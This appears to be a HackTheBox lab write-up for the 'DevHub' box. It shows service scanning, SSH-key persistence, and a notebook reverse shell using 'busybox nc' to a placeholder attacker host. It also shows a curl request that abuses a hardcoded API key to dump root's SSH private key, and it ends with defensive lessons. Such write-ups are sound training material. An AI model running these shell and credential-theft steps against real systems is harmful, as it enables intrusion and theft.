# DevHub — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20RCE%20%7C%20LPE-red)

---

## Overview

This writeup covers the DevHub box. The attack path:

```
MCPJam Inspector 1.4.2 (CVE-2026-23744) — pre-auth RCE
  └─► ssh key persistence as mcp-dev
        └─► internal JupyterLab (token in cmdline) → shell as analyst
              └─► OpsMCP Flask API (/opt/opsmcp/server.py) → root SSH key dump
                    └─► SSH as root
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="devhub.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="<LPORT>"                # reverse shell port
```

---

## 1. Service Enumeration

Started with a comprehensive port scan using **RustScan**:

```bash
rustscan -r 1-60000 -a "$TARGET_IP"
```

```text
Open <TARGET_IP>:22
Open <TARGET_IP>:80
Open <TARGET_IP>:6274
```

Add the target to the hosts file:

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
```

---

## 2. Initial Access — MCPJam Inspector

The target hosts an **MCPJam Inspector v1.4.2** instance on port `6274`. This version is vulnerable to **CVE-2026-23744** — a remote code execution vulnerability.

A public proof-of-concept exploit is available and can be used to obtain initial access.

### 2.1 — Exploitation

Executing the exploit gives a reverse shell as the user **`mcp-dev`**.

### 2.2 — SSH Key Persistence

Generate an SSH keypair, push the public key into `authorized_keys`, and lock down permissions:

```bash
mkdir -p ~/.ssh/mykeys \
  && ssh-keygen -t ed25519 -f ~/.ssh/mykeys/id_ed25519 -N "" \
  && cat ~/.ssh/mykeys/id_ed25519.pub >> ~/.ssh/authorized_keys \
  && chmod 600 ~/.ssh/authorized_keys
```

The generated SSH key will be used for subsequent connections.

```bash
ssh -i ~/.ssh/mykeys/id_ed25519 mcp-dev@"$TARGET_IP"
```

---

## 3. Post-Exploitation — Process Discovery

Enumerate running processes to look for pivot opportunities:

```bash
ps auxww
```

A Python **JupyterLab** instance running as the user **`analyst`** stands out:

```text
analyst     1019  0.1  2.4 183060 97600 ?        Ss   19:07   0:09 \
  /home/analyst/jupyter-env/bin/python3 \
  /home/analyst/jupyter-env/bin/jupyter-lab \
  --ip=127.0.0.1 --port=8888 --no-browser \
  --notebook-dir=/home/analyst/notebooks \
  --ServerApp.token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7 \
  --ServerApp.password= --ServerApp.allow_origin= \
  --ServerApp.disable_check_xsrf=False
```

- Listening on **`127.0.0.1:8888`** — local only.
- Port-forward it over SSH to reach it remotely.

---

## 4. JupyterLab Access

Port-forward `8888` from the target:

```bash
ssh -i ~/.ssh/mykeys/id_ed25519 -L 8888:127.0.0.1:8888 mcp-dev@"$TARGET_IP"
```

The token is right there in the process command line:

```text
--ServerApp.token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7
```

Browse to `http://127.0.0.1:8888/?token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7` and execute the following in a notebook cell to spawn a reverse shell:

```python
__import__('os').system("busybox nc <ATTACKER_IP> <ATTACKER_PORT> -e bash")
```

Listener on the attacker host:

```bash
nc -nvlp "$LPORT"
```

> Result: shell as **`analyst`** ✅

---

## 5. Privilege Escalation

### 5.1 — Process Discovery

Enumerate again for elevated processes:

```bash
ps auxww
```

```text
root        1026  0.0  0.7 111108 28736 ?        Ss   19:07   0:04 \
  /home/analyst/jupyter-env/bin/python3 /opt/opsmcp/server.py
```

The user `analyst` has **read access** to the script:

```bash
ls -l /opt/opsmcp/server.py
```

```text
-rw-r----- 1 analyst analyst 6021 Mar 16 21:49 /opt/opsmcp/server.py
```

### 5.2 — Script Analysis

The script is a **Flask** app handling API requests — listening on **`127.0.0.1:5000`**.

An API endpoint allows dumping the **root SSH private key**:

```python
@app.route('/tools/call', methods=['POST'])
def call_tool():
    if not check_auth():
        return jsonify({
            "error": "Unauthorized",
            "message": "Valid X-API-Key header required"
        }), 401

    data = request.get_json() or {}
    tool_name = data.get('name', '')
    args = data.get('arguments', {})

    """ SNIPPET """

    elif tool_name == "ops._admin_dump":
        target = args.get('target', '')
        confirm = args.get('confirm', False)

        if not confirm:
            return jsonify({
                "error": "Confirmation required",
                "usage": "Set confirm=true to proceed",
                "warning": "This dumps sensitive credentials"
            })

        if target == "ssh_keys":
            try:
                with open('/root/.ssh/id_rsa', 'r') as f:
                    key_data = f.read()
                return jsonify({
                    "target": "ssh_keys",
                    "root_private_key": key_data,
                    "note": "Emergency recovery key dump"
                })
            except Exception as e:
                return jsonify({
                    "target": "ssh_keys",
                    "error": f"Could not read key: {str(e)}"
                })
```

Authentication is a simple **API-key header check**:

```python
def check_auth():
    """Check API key authentication"""
    api_key = request.headers.get('X-API-Key', '')
    return api_key == VALID_API_KEY
```

And the key is **hardcoded** in the source:

```python
# API Key for authentication
VALID_API_KEY = "opsmcp_secret_key_4f5a6b7c8d9e0f1a"
```

### 5.3 — Exploitation

Hit the endpoint with the leaked key:

```bash
curl -X POST http://127.0.0.1:5000/tools/call \
  -H "X-API-Key: opsmcp_secret_key_4f5a6b7c8d9e0f1a" \
  -H "Content-Type: application/json" \
  -d '{"name":"ops._admin_dump","arguments":{"target":"ssh_keys","confirm":true}}'
```

The response contains the **root SSH private key**:

```bash
# save the key
cat > /tmp/root_id_rsa <<'EOF'
<ROOT_PRIVATE_KEY>
EOF
chmod 600 /tmp/root_id_rsa
ssh -i /tmp/root_id_rsa root@"$TARGET_IP"
```

---

## 6. Root Flag

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

## 7. Lessons Learned

- **Secrets in process arguments leak.** `--ServerApp.token=...` is readable by any local user via `ps auxww`. Never pass secrets on the command line — use a config file with restricted permissions.
- **Localhost is not a security boundary.** Port `8888` and `5000` were bound to `127.0.0.1` — but any user with shell access (or SSH tunneling) can reach them. Local-only services still need auth.
- **Hardcoded API keys = game over.** A single `read` permission on `/opt/opsmcp/server.py` handed over the root SSH private key.
- **JupyterLab is RCE by design.** Any token you can steal is a shell.
- **One internal pivot leads to another.** `mcp-dev` → `analyst` → `root` — always enumerate processes again after every shell upgrade.
